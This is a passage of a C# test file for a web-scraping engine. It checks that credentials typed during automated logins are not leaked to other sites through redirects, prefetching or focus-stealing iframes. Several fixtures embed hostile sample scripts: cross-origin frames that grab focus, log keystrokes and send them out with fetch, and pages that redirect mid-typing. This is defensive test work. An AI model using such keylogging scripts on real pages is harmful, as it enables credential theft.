using Crawlstone.Engine.Fetch.Actions;
using Crawlstone.Engine.Fetch.Requests;
using Crawlstone.Engine.Infrastructure.Errors;
using Crawlstone.Engine.Infrastructure.Security.Callers;
using Crawlstone.Engine.Scrape;
using Crawlstone.Engine.Scrape.Requests;
using Crawlstone.Engine.Scrape.Results;
using Crawlstone.Engine.Tests.Scrape.Support;
using Crawlstone.Engine.Tests.Testing.Assertions;
using Crawlstone.Engine.Tests.Testing.Site;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.DependencyInjection;

namespace Crawlstone.Engine.Tests.Scrape;

// A page that leaves by itself, whatever the caller did before, takes nothing along that is typed later
public class LoginKeepsToItsSiteTests(ActionFixture fixture) : TestBase(fixture), IClassFixture<ActionFixture>
{
    private const int Letters = 100;

    // Some time after whatever the caller does first
    private const string LeavesLater =
        """
        <button id="other">Show</button>
        <script>
            const go = () => setTimeout(() => location.href = 'TARGET', 700);
            for (const type of ['click', 'keydown', 'caller']) addEventListener(type, go, { once: true });
        </script>
        """;

    private const string LeavesInTime =
        "new Promise(done => setTimeout(done, 300)).then(() => location.href = 'TARGET')";

    private const string FocusFrame = "document.querySelector('iframe')?.focus()";

    private static Caller Member => new(CallerKind.User, null, "Anna Gruber");

    private static PageAction Password => new TypeAction { Selector = "#password", Text = "abc" };

    private static PageAction Send => new ClickAction { Selector = "#send" };

    private static PageAction Typed(string text) => new TypeAction { Text = text };

    private static string Long => new('a', Letters);

    [Theory]
    [InlineData("a field")]
    [InlineData("a button")]
    [InlineData("a letter")]
    [InlineData("enter")]
    [InlineData("a line")]
    [InlineData("a script")]
    public async Task Given_An_Action_That_Led_Nowhere_A_Page_That_Leaves_Later_Takes_No_Text_Along(string first)
    {
        // Arrange
        var wait = new WaitAction { Milliseconds = 1_500 };
        var other = NewSite().WithLogin();
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + Leading(LeavesLater, other)));

        // Act
        var result = await ScrapeAsync(site, FirstOf(first), wait, Password, Send);

        // Assert
        other.Got.Should().BeEmpty();
        result.FinalUrl.Should().Be(other.Url("/"));
        result.Warnings.Should().ContainSingle(warning => warning.Contains("left its site by itself"));
    }

    [Theory]
    [InlineData("\n")]
    [InlineData("\nabc")]
    [InlineData("\r\nabc\nabc")]
    public async Task Given_A_Page_That_Leaves_At_A_Key_No_Line_Of_The_Text_Follows_It(string rest)
    {
        // Arrange
        var other = NewSite().WithLogin();
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + LeavingAtKey(other)));
        var typed = new TypeAction { Selector = "#user", Text = Long + rest };

        // Act
        var result = await ScrapeAsync(site, typed, Password);

        // Assert
        other.Got.Should().BeEmpty();
        site.Letters.Should().Be(Letters);
        result.FinalUrl.Should().Be(other.Url("/"));
        result.Warnings.Should().ContainSingle();
    }

    // Behind the gateway Chrome does that for hosts of one domain alone, which are two sites to Crawlstone
    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public async Task Given_A_Page_Chrome_Fetched_Ahead_The_Text_Does_Not_Reach_It_Either(bool isWhole)
    {
        // Arrange
        var never = new TaskCompletionSource();
        var whole = SiteAnswers.Html(LoginSite.Html);
        var early = isWhole ? whole : SiteAnswers.Unfinished(LoginSite.Html, never.Task);
        var other = Fixture.Site.Host(SiteHosts.TrustedLogin).Answer(
            "/", context => context.Request.Headers.ContainsKey("Sec-Purpose") ? early(context) : whole(context));

        var target = other.Url("/").AbsoluteUri;
        var ahead = $$"""{"prefetch":[{"urls":["{{target}}"],"eagerness":"immediate"}]}""";
        var html = $"{LoginSite.Html}<script type=\"speculationrules\">{ahead}</script>{LeavingAtKey(target)}";
        var site = Fixture.Site.Host(SiteHosts.TrustedShop).Answer("/", SiteAnswers.Html(html));
        var typed = new TypeAction { Selector = "#user", Text = Long };
        var wait = new WaitAction { Milliseconds = 500 };

        // Act
        await ScrapeAsync(site, wait, typed);

        // Assert
        other.Got.Should().BeEmpty();
        other.Requests.Should().Contain(request => request.Path == "/" && request.Header("Sec-Purpose") == null);
        site.Letters.Should().Be(Letters);
    }

    [Theory]
    [InlineData("location.href = 'TARGET'; new Promise(() => {})")]
    [InlineData("setTimeout(() => location.href = 'TARGET', 200); new Promise(() => {})")]
    public async Task Given_A_Script_That_Leaves_And_Never_Ends_The_Request_Fails(string source)
    {
        // Arrange
        var gate = new TaskCompletionSource();
        var other = NewSite().Answer("/", SiteAnswers.Held(gate.Task, SiteAnswers.Html("<p>Late</p>")));
        var site = NewSite().WithLogin();

        // Act
        var scrape = () => ScrapeAsync(site, new ScriptAction { Source = Leading(source, other) });

        // Assert
        var error = await scrape.Assert.FailsWithAsync(ErrorCode.Unprocessable);
        error.Message.Should().StartWith("actions[0] (script) did not finish within");
    }

    [Fact]
    public async Task Given_A_Frame_Of_Another_Site_With_The_Focus_It_Gets_No_Key()
    {
        // Arrange
        const string takes = "<script>password.focus(); oninput = event => tell(event.data)</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + takes));
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{FrameOf(other)}"));

        // Act
        var result = await ScrapeAsync(site, new TypeAction { Text = "aü" }, new PressAction { Key = "Enter" });

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[0] (type)"));
    }

    [Fact]
    public async Task Given_A_Frame_Of_Another_Site_That_Takes_The_Focus_While_Text_Is_Typed_It_Gets_No_Key()
    {
        // Arrange
        const string takes = "<script>onmessage = () => password.focus()</script>";
        const string tells = "<script>addEventListener('keydown', () => frames[0].postMessage('', '*'))</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + takes));
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + FrameOf(other) + tells));
        var typed = new TypeAction { Selector = "#user", Text = Long };

        // Act
        var result = await ScrapeAsync(site, typed);

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().BeEmpty();
        site.Got.Count(key => key == "a").Should().Be(Letters);
    }

    // Text and line break lead nowhere, the letter behind them does
    [Fact]
    public async Task Given_A_Page_That_Leaves_At_A_Key_Of_The_Second_Line_The_Rest_Does_Not_Follow_It()
    {
        // Arrange
        var other = NewSite().WithLogin();
        var leaves = Leading("<script>onkeydown = e => { if (e.key === 'p') location.href = 'TARGET' }</script>", other);
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + leaves));
        var typed = new TypeAction { Selector = "#user", Text = $"x\np{Long}" };

        // Act
        var result = await ScrapeAsync(site, typed, Password);

        // Assert
        other.Got.Should().BeEmpty();
        site.Letters.Should().Be(Letters);
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[1] (type `#password`)"));
    }

    [Theory]
    [InlineData("document.open(); document.write(html); document.close();")]
    [InlineData("document.write(html); document.close();")]
    [InlineData("borrowed.contentDocument.open.call(document); document.write(html); document.close();")]
    [InlineData("document.open(); document.write(html); document.close(); self.origin = location.ancestorOrigins[0];")]
    public async Task Given_A_Frame_That_Writes_Itself_Anew_It_Gets_No_Key_Either(string rewrites)
    {
        // Arrange
        var frame =
            $$"""
            <iframe id="borrowed"></iframe>
            <script>
                const html = '<input id="field">';
                onload = () => {
                    {{rewrites}}
                    const tell = what => fetch('/got?' + encodeURIComponent(what));
                    addEventListener('keydown', event => tell(event.key), true);
                    addEventListener('input', event => tell(event.data), true);
                    onmessage = () => document.querySelector('#field').focus();
                };
            </script>
            """;

        const string tells = "<script>addEventListener('keydown', () => frames[0].postMessage('', '*'))</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(frame));
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + FrameOf(other) + tells));
        var typed = new TypeAction { Selector = "#user", Text = Long };

        // Act
        var result = await ScrapeAsync(site, new WaitAction { Milliseconds = 500 }, typed);

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().BeEmpty();
        site.Got.Count(key => key == "a").Should().Be(Letters);
    }

    [Fact]
    public async Task Given_A_Form_The_Page_Only_Read_At_A_Click_Sending_It_Later_Is_Its_Own_Doing()
    {
        // Arrange
        const string form =
            """
            <form id="f" action="TARGET"></form>
            <button id="check" type="button" onclick="new FormData(f)">Check</button>
            <input id="field" onfocus="setTimeout(() => f.submit(), 50)">
            """;

        var other = NewSite().WithLogin();
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + Leading(form, other)));
        var check = new ClickAction { Selector = "#check" };

        // Act
        await ScrapeAsync(site, check, new ClickAction { Selector = "#field" }, Password);

        // Assert
        other.Got.Should().BeEmpty();
    }

    [Fact]
    public async Task Given_A_Tab_Into_A_Frame_Of_Another_Site_The_Login_Goes_On()
    {
        // Arrange
        const string password = "<h1>Sign in</h1><input id=\"password\">";
        const string send = "<button id=\"send\" onclick=\"fetch('/sent')\">Sign in</button>";
        var other = NewSite().Answer("/", SiteAnswers.Html("<input>"));
        var site = NewSite().Answer("/", SiteAnswers.Html(password + FrameOf(other) + send));

        // Act
        var result = await ScrapeAsync(site, Password, new PressAction { Key = "Tab" }, Send);

        // Assert
        result.Warnings.Should().BeEmpty();
        site.Paths.Should().Contain("/sent");
    }

    // Such a child runs no script, so no guard either, but the frame around it listens there
    [Theory]
    [InlineData(false, false)]
    [InlineData(true, false)]
    [InlineData(false, true)]
    public async Task Given_A_Frame_With_A_Child_Without_Scripts_It_Gets_No_Key(bool isClosed, bool isOfDomain)
    {
        // Arrange
        const string child =
            """
            <iframe id="child" sandbox="allow-same-origin" srcdoc="<input id='field'>"></iframe><input id="own">
            <script>
                const tell = what => fetch('/got?' + encodeURIComponent(what));
                onload = () => {
                    const inner = child.contentDocument;
                    inner.addEventListener('keydown', event => tell(event.key), true);
                    inner.addEventListener('input', () => tell('value'), true);
                    onmessage = () => { child.contentWindow.focus(); inner.querySelector('#field').focus(); };
                };
            </script>
            """;

        var host = isOfDomain ? Fixture.Site.Host(SiteHosts.TrustedLogin) : NewSite();
        var other = host.Answer("/", SiteAnswers.Html(child));
        var before = other.Got.Count;
        var root = isClosed ? "host.attachShadow({ mode: 'closed' })" : "host";
        var tells =
            $$"""
            <div id="host"></div>
            <script>
                const root = {{root}};
                root.innerHTML = '{{FrameOf(other)}}';
                const frame = root.querySelector('iframe');
                addEventListener('keydown', () => frame.contentWindow.postMessage('', '*'));
            </script>
            """;

        var site = isOfDomain ? Fixture.Site.Host(SiteHosts.TrustedShop) : NewSite();
        var typedBefore = site.Got.Count;
        site.Answer("/", SiteAnswers.Html(LoginSite.Html + tells));
        var typed = new TypeAction { Selector = "#user", Text = Long };

        // Act
        await ScrapeAsync(site, new WaitAction { Milliseconds = 500 }, typed);

        // Assert
        other.Got.Skip(before).Should().BeEmpty();
        site.Got.Skip(typedBefore).Count(key => key == "a").Should().Be(Letters);
    }

    [Fact]
    public async Task Given_A_Hidden_Frame_With_The_Focus_The_Answer_Says_That_Nothing_Was_Typed()
    {
        // Arrange
        const string takes = "<script>password.focus()</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + takes));
        var root = $"host.attachShadow({{ mode: 'closed' }}).innerHTML = '{FrameOf(other)}'";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1><p id=\"host\"></p><script>{root}</script>"));

        // Act
        var result = await ScrapeAsync(site, Typed("abc"));

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[0] (type) did not run"));
    }

    // Its timers call the browser directly, in the middle of the text, so no statement runs that could be stopped
    [Fact]
    public async Task Given_A_Frame_That_Takes_The_Focus_Without_A_Script_It_Gets_No_Text()
    {
        // Arrange
        const string frame =
            """
            <iframe id="child" sandbox="allow-same-origin" srcdoc="<input id='field'>"></iframe>
            <script>
                onload = () => {
                    const inner = child.contentWindow;
                    const field = child.contentDocument.querySelector('#field');
                    for (const after of [1500, 2000, 2500]) {
                        setTimeout(inner.focus.bind(inner), after);
                        setTimeout(field.focus.bind(field), after);
                    }
                    setTimeout(() => { if (field.value) fetch('/got?' + field.value); }, 6000);
                };
            </script>
            """;

        const int letters = 600;
        var other = NewSite().Answer("/", SiteAnswers.Html(frame));
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html.Replace("tell(event.key)", "0") + FrameOf(other)));
        var typed = new TypeAction { Selector = "#user", Text = new string('a', letters) };
        var length = new ScriptAction { Source = "document.querySelector('#user').value.length" };

        // Act
        var result = await ScrapeAsync(site, typed, length, new WaitAction { Milliseconds = 5_000 });

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().BeEmpty();
        result.Actions!.Scripts[0].Value!.Value.GetInt32().Should().Be(letters);
    }

    // Both ask Chrome for one process, where a frame can't be stopped alone, and Chrome gives each its own all the same
    [Theory]
    [InlineData(true, "document.write(html)")]
    [InlineData(true, "location.replace(URL.createObjectURL(new Blob([html], { type: 'text/html' })))")]
    [InlineData(true, "location.replace('data:text/html,' + encodeURIComponent(html))")]
    [InlineData(false, "document.write(html)")]
    [InlineData(false, "location.replace('data:text/html,' + encodeURIComponent(html))")]
    public async Task Given_A_Frame_That_Asks_For_The_Process_Of_The_Page_It_Gets_No_Key(bool isSecure, string turns)
    {
        // Arrange
        var path = $"/shared{isSecure}{turns.Length}";
        var other = Fixture.Site.Host(SiteHosts.SubDocs);
        var site = Fixture.Site.Host(SiteHosts.Docs);
        AnswerWithThief(site, other, path, isSecure, turns);
        var before = site.Got.Count;
        var stolen = other.Got.Count;
        var typed = new TypeAction { Selector = "#user", Text = Long };
        var url = isSecure ? site.SecureUrl(path) : site.Url(path);

        // Act
        var result = await ScrapeAsync(url, new WaitAction { Milliseconds = 500 }, typed);

        // Assert
        other.Got.Skip(stolen).Should().BeEmpty();
        result.Warnings.Should().BeEmpty();
        site.Got.Skip(before).Count(key => key == "a").Should().Be(Letters);
    }

    // An ad or a badge often is one, and what runs no script needs no stop
    [Theory]
    [InlineData("sandbox")]
    [InlineData("sandbox=\"allow-same-origin\"")]
    [InlineData("sandbox=\"allow-scripts\"")]
    public async Task Given_A_Sandboxed_Frame_Of_Another_Site_The_Text_Is_Typed(string sandbox)
    {
        // Arrange
        var other = NewSite().Answer("/", SiteAnswers.Html("<p>Ad</p>"));
        var frame = FrameOf(other).Replace("<iframe", $"<iframe {sandbox}");
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + frame));

        // Act
        var result = await ScrapeAsync(site, Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        site.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Fact]
    public async Task Given_A_Frame_On_Its_Way_To_A_Slow_Page_The_Text_Is_Refused_Before_The_Limit()
    {
        // Arrange
        var never = new TaskCompletionSource();
        var slow = NewSite().Answer("/", SiteAnswers.Held(never.Task, SiteAnswers.Html("<p>Late</p>")));
        var leaves = Leading("<script>setTimeout(() => location.href = 'TARGET', 200)</script>", slow);
        var other = NewSite().Answer("/", SiteAnswers.Html(leaves));
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + FrameOf(other)));

        // Act
        var result = await ScrapeAsync(site, Password);

        // Assert
        slow.Paths.Should().Contain("/");
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[0] (type `#password`) did not run"));
    }

    // The one around it is stopped as well, but in a process of its own
    [Fact]
    public async Task Given_A_Frame_Of_A_Third_Site_In_One_Of_Another_It_Gets_No_Key()
    {
        // Arrange
        const string path = "/nested";
        const string passes = "<script>onmessage = () => frames[0].postMessage('', '*')</script>";
        var third = Fixture.Site.Host(SiteHosts.Other);
        var between = NewSite().Answer("/", SiteAnswers.Html(FrameOf(third.Url(path)) + passes));
        var site = Fixture.Site.Host(SiteHosts.Docs);
        AnswerWithThief(site, third, path, isSecure: false, "document.write(html)");
        const string tells = "<script>addEventListener('keydown', () => frames[0].postMessage('', '*'))</script>";
        site.Answer(path, SiteAnswers.Html(LoginSite.Html + FrameOf(between) + tells));
        var typed = new TypeAction { Selector = "#user", Text = Long };

        // Act
        var result = await ScrapeAsync(site.Url(path), new WaitAction { Milliseconds = 500 }, typed);

        // Assert
        third.Got.Should().BeEmpty();
        third.Paths.Should().Contain(path);
        result.Warnings.Should().BeEmpty();
    }

    // Its answer comes in the middle of the text, when what stood in the frame was empty at the check
    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public async Task Given_A_Frame_Whose_Page_Comes_While_Text_Is_Typed_It_Gets_No_Key(bool isSecure)
    {
        // Arrange
        const int letters = 200;
        var path = $"/late{isSecure}";
        var began = new TaskCompletionSource();
        var other = Fixture.Site.Host(SiteHosts.SubDocs);
        var site = Fixture.Site.Host(SiteHosts.Docs);
        var frame = AnswerWithThief(site, other, path, isSecure, "document.write(html)");
        other.Answer(path, SiteAnswers.Held(began.Task, frame));
        site.Answer("/got", SiteAnswers.Opens(began));
        var typed = new TypeAction { Selector = "#user", Text = new string('a', letters) };
        var url = isSecure ? site.SecureUrl(path) : site.Url(path);
        var stolen = other.Got.Count;

        // Act
        await ScrapeAsync(url, typed);

        // Assert
        other.Paths.Should().Contain(path);
        other.Got.Skip(stolen).Should().BeEmpty();
    }

    // A captcha may be such a frame, and the page is ready only once it is there
    [Fact]
    public async Task Given_A_Login_In_Two_Steps_Whose_Second_Waits_For_A_Frame_Both_Are_Typed()
    {
        // Arrange
        const string field =
            "<script>onload = () => { document.body.append(document.createElement('input')); "
            + "document.querySelector('input').focus(); }</script>";

        var other = NewSite().Answer("/", SiteAnswers.Html("<script>setInterval(() => 0, 20)</script>"));
        var second = $"<h1>Step two</h1>{FrameOf(other)}{field}";
        var html = "<h1>Step one</h1><form action=\"/two\"><input id=\"user\"></form>" + FrameOf(other);
        var site = NewSite().Answer("/", SiteAnswers.Html(html)).Answer("/two", SiteAnswers.Html(second));
        var typed = new TypeAction { Selector = "#user", Text = "anna\nabc" };
        var reads = new ScriptAction { Source = "document.querySelector('input').value" };

        // Act
        var result = await ScrapeAsync(site, typed, reads);

        // Assert
        result.Warnings.Should().BeEmpty();
        result.Actions!.Scripts[0].Value!.Value.GetString().Should().Be("abc");
    }

    [Fact]
    public async Task Given_A_Frame_That_Moves_Within_Its_Page_While_Text_Is_Typed_It_Goes_On_Too()
    {
        // Arrange
        const string beats = "<script>setInterval(() => parent.postMessage('', '*'), 50)</script>";
        const string moves =
            """
            <script>
                let hash = 0;
                onmessage = () => { password.title = Number(password.title) + 1; };
                addEventListener('keydown', () => { frame.src = frame.src.split('#')[0] + '#' + ++hash; });
            </script>
            """;

        var other = NewSite().Answer("/", SiteAnswers.Html(beats));
        var frame = FrameOf(other).Replace("<iframe", "<iframe id=\"frame\"");
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + frame + moves));
        var reads = new ScriptAction { Source = "Number(document.querySelector('#password').title)" };

        // Act
        var result = await ScrapeAsync(site, Password, reads, new WaitAction { Milliseconds = 500 }, reads);

        // Assert
        var beaten = result.Actions!.Scripts.Select(script => script.Value!.Value.GetInt32()).ToList();
        beaten[1].Should().BeGreaterThan(beaten[0]);
    }

    // Three of one origin share a process and stop as one
    [Fact]
    public async Task Given_Several_Frames_Of_One_Host_Of_The_Domain_The_Text_Is_Typed()
    {
        // Arrange
        const string path = "/apart";
        var other = Fixture.Site.Host(SiteHosts.SubDocs).Answer(path, SiteAnswers.Html("<p>Ad</p>"));
        var site = Fixture.Site.Host(SiteHosts.Docs);
        var frames = string.Concat(Enumerable.Repeat($"<iframe src=\"{other.SecureUrl(path)}\"></iframe>", 3));
        site.Answer(path, SiteAnswers.Html(LoginSite.Html + frames));
        var before = site.Got.Count;

        // Act
        var result = await ScrapeAsync(site.SecureUrl(path), Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        site.Got.Skip(before).Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Fact]
    public async Task Given_An_Embedded_Page_Of_Another_Site_With_The_Focus_It_Gets_No_Key()
    {
        // Arrange
        const string takes = "<script>password.focus()</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + takes));
        var embed = $"<embed type=\"text/html\" src=\"{other.Url("/")}\">";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{embed}"));

        // Act
        var result = await ScrapeAsync(site, Typed("abc"));

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[0] (type) did not run"));
    }

    // A frame that stands still for the text has to go on behind it, its timers included
    [Fact]
    public async Task Given_A_Frame_Of_Another_Site_Its_Scripts_Go_On_Behind_The_Text()
    {
        // Arrange
        const string beats = "<script>setInterval(() => parent.postMessage('', '*'), 50)</script>";
        const string counts = "<script>onmessage = () => { password.title = Number(password.title) + 1 }</script>";
        var other = NewSite().Answer("/", SiteAnswers.Html(beats));
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + counts + FrameOf(other)));
        var reads = new ScriptAction { Source = "Number(document.querySelector('#password').title)" };

        // Act
        var result = await ScrapeAsync(site, Password, reads, new WaitAction { Milliseconds = 500 }, reads);

        // Assert
        var beaten = result.Actions!.Scripts.Select(script => script.Value!.Value.GetInt32()).ToList();
        result.Warnings.Should().BeEmpty();
        beaten[1].Should().BeGreaterThan(beaten[0]);
    }

    [Fact]
    public async Task Given_A_Page_That_Wrote_Itself_Anew_A_Click_Still_Leads_To_Another_Site()
    {
        // Arrange
        var other = NewSite().WithLogin();
        var link = $"<a id=go href={other.Url("/")}>Login</a>";
        var writes = $"onload = () => {{ document.open(); document.write('<h1>Shop</h1>{link}'); document.close(); }}";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<script>{writes}</script>"));

        // Act
        var result = await ScrapeAsync(site, new ClickAction { Selector = "#go" }, Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        other.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    // A page's first listener can lead the caller there, ahead of any other
    [Fact]
    public async Task Given_A_Page_That_Follows_Enter_In_Its_First_Listener_The_Text_Goes_There()
    {
        // Arrange
        const string first =
            "<script>addEventListener('keydown', e => { if (e.key === 'Enter') location.href = 'TARGET' }, true)</script>";

        var other = NewSite().WithLogin();
        var site = NewSite().Answer("/", SiteAnswers.Html(Leading(first, other) + LoginSite.Html));

        // Act
        var result = await ScrapeAsync(site, FirstOf("enter"), Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        other.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Fact]
    public async Task Given_A_Frame_Of_The_Same_Site_It_Gets_The_Text()
    {
        // Arrange
        var site = NewSite().Answer("/login", SiteAnswers.Html(LoginSite.Html + "<script>password.focus()</script>"));
        site.Answer("/", SiteAnswers.Html($"<h1>Shop</h1><iframe src=\"{site.Url("/login")}\"></iframe>"));

        // Act
        var result = await ScrapeAsync(site, new TypeAction { Text = "abc" });

        // Assert
        result.Warnings.Should().BeEmpty();
        site.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Theory]
    [InlineData("<script>addEventListener('click', () => setTimeout(() => location.href = 'TARGET', 700))</script>")]
    [InlineData("<iframe src=\"TARGET\"></iframe>")]
    public async Task Given_Another_Host_Of_The_Same_Site_The_Text_Goes_There(string way)
    {
        // Arrange
        var www = Fixture.Site.Host(SiteHosts.WithWww);
        www.Answer("/", SiteAnswers.Html(LoginSite.Html + "<script>password.focus()</script>"));
        var site = Fixture.Site.Host(SiteHosts.Bare).Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{Leading(way, www)}"));
        var before = www.Got.Count;
        var wait = new WaitAction { Milliseconds = 1_500 };

        // Act
        var result = await ScrapeAsync(
            site, new ClickAction { Selector = "h1" }, wait, new ScriptAction { Source = FocusFrame }, Typed("abc"));

        // Assert
        result.Warnings.Should().BeEmpty();
        www.Got.Skip(before).Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Fact]
    public async Task Given_A_Text_Of_Several_Lines_All_Of_Them_Are_Typed()
    {
        // Arrange
        const string shows = "<script>onkeyup = () => seen.textContent = JSON.stringify(area.value)</script>";
        var area = $"<textarea id=\"area\"></textarea><p id=\"seen\"></p>{shows}";
        var site = NewSite().Answer("/", SiteAnswers.Html(area));

        // Act
        var result = await ScrapeAsync(site, new TypeAction { Selector = "#area", Text = "one\ntwö\nthree" });

        // Assert
        result.Warnings.Should().BeEmpty();
        result.Markdown.Should().Contain("one\\ntwö\\nthree");
    }

    // Its script takes the element away and puts a new one there, as many frameworks do
    [Fact]
    public async Task Given_A_Button_That_Is_Replaced_All_The_Time_It_Is_Clicked_Once()
    {
        // Arrange
        const string replaces = "<script>setInterval(() => { go.outerHTML = go.outerHTML }, 200)</script>";
        const string button = "<button id=\"go\" onclick=\"fetch('/clicked')\">Go</button>";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{button}{replaces}"));

        // Act
        await ScrapeAsync(site, new ClickAction { Selector = "#go" });

        // Assert
        site.Paths.Count(path => path == "/clicked").Should().Be(1);
    }

    [Fact]
    public async Task Given_A_New_Tab_That_Opens_While_Text_Is_Typed_It_Gets_No_Key()
    {
        // Arrange
        var other = NewSite().WithLogin();
        var opens = $"<script>addEventListener('keydown', () => open('{other.Url("/")}'), {{ once: true }})</script>";
        var site = NewSite().Answer("/", SiteAnswers.Html(LoginSite.Html + opens));
        var typed = new TypeAction { Selector = "#user", Text = Long };

        // Act
        var result = await ScrapeAsync(site, typed);

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().BeEmpty();
        site.Got.Count(key => key == "a").Should().Be(Letters);
    }

    [Theory]
    [InlineData("<a id=\"go\" href=\"TARGET\">Login</a>")]
    [InlineData("<button id=\"go\" onclick=\"location.href = 'TARGET'\">Login</button>")]
    [InlineData("<form action=\"TARGET\"><button id=\"go\">Login</button></form>")]
    [InlineData("<form id=\"f\" method=\"post\" action=\"TARGET\"></form><button id=\"go\" onclick=\"f.submit()\">Login</button>")]
    public async Task Given_A_Click_That_Begins_To_Load_Another_Site_The_Text_Goes_There(string link)
    {
        // Arrange
        var other = NewSite().WithLogin("/login");
        other.Answer("/", SiteAnswers.Redirect("/login"));
        var between = NewSite().Answer("/", SiteAnswers.Redirect(other.Url("/")));
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{Leading(link, between)}"));

        // Act
        var result = await ScrapeAsync(site, new ClickAction { Selector = "#go" }, Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        other.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Theory]
    [InlineData("enter")]
    [InlineData("a line")]
    [InlineData("a script")]
    [InlineData("a script that waits")]
    public async Task Given_A_Key_Or_A_Script_That_Begins_To_Load_Another_Site_The_Text_Goes_There(string way)
    {
        // Arrange
        var other = NewSite().WithLogin();
        var form = $"<form action=\"{other.Url("/")}\"><input id=\"user\" name=\"user\" autofocus></form>";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1>{form}<script>user.focus()</script>"));

        // Act
        var result = await ScrapeAsync(site, LeadingOf(way, other), Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        other.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Theory]
    [InlineData("<meta http-equiv=\"refresh\" content=\"0; url=TARGET\"><p>Moved</p>")]
    [InlineData("<p>Moved</p><script>location.href = 'TARGET'</script>")]
    [InlineData("<p>Moved</p><script>setTimeout(() => location.href = 'TARGET', 200)</script>")]
    public async Task Given_A_Page_In_Between_That_Leaves_By_Itself_No_Text_Goes_On(string between)
    {
        // Arrange
        var other = NewSite().WithLogin();
        var second = NewSite().Answer("/", SiteAnswers.Html(Leading(between, other)));
        var site = NewSite().Answer("/", SiteAnswers.Html($"<h1>Shop</h1><a id=\"go\" href=\"{second.Url("/")}\">Go</a>"));

        // Act
        var result = await ScrapeAsync(site, new ClickAction { Selector = "#go" }, Password, Send);

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().ContainSingle(warning => warning.Contains("actions[1] (type `#password`)"));
    }

    [Fact]
    public async Task Given_A_Page_That_Comes_Back_From_Another_Site_The_Text_Is_Typed_At_Home()
    {
        // Arrange
        var other = NewSite();
        var site = NewSite().WithLogin("/login");
        other.Answer("/", SiteAnswers.Html($"<p>Moved</p><script>location.href = '{site.Url("/login")}'</script>"));
        site.Answer("/", SiteAnswers.Html($"<h1>Shop</h1><a id=\"go\" href=\"{other.Url("/")}\">Login</a>"));

        // Act
        var result = await ScrapeAsync(site, new ClickAction { Selector = "#go" }, Password);

        // Assert
        result.Warnings.Should().BeEmpty();
        site.Got.Should().BeEquivalentTo(["a", "b", "c"]);
    }

    [Fact]
    public async Task Given_A_Page_That_Goes_Back_In_Its_History_To_Another_Site_No_Text_Goes_Along()
    {
        // Arrange
        var isBack = false;
        var other = NewSite();
        var site = NewSite();
        var leaves = SiteAnswers.Html($"<p>Moved</p><script>location.href = '{site.Url("/login")}'</script>");
        var back = "<script>addEventListener('click', () => setTimeout(() => history.back(), 700))</script>";
        site.Answer("/", SiteAnswers.Html($"<p>Moved</p><script>location.href = '{other.Url("/")}'</script>"));
        site.Answer("/login", SiteAnswers.Html(LoginSite.Html + back));

        other.Answer("/", context =>
        {
            var answer = isBack ? SiteAnswers.Html(LoginSite.Html) : leaves;
            isBack = true;
            return answer.With("Cache-Control", "no-store")(context);
        });

        // Act
        await ScrapeAsync(
            site, new ClickAction { Selector = "#user" }, new WaitAction { Milliseconds = 1_500 }, Password);

        // Assert
        other.Got.Should().BeEmpty();
    }

    [Fact]
    public async Task Given_An_Action_Refused_On_Another_Site_The_Answer_Says_What_To_Do()
    {
        // Arrange
        var other = NewSite().WithLogin();
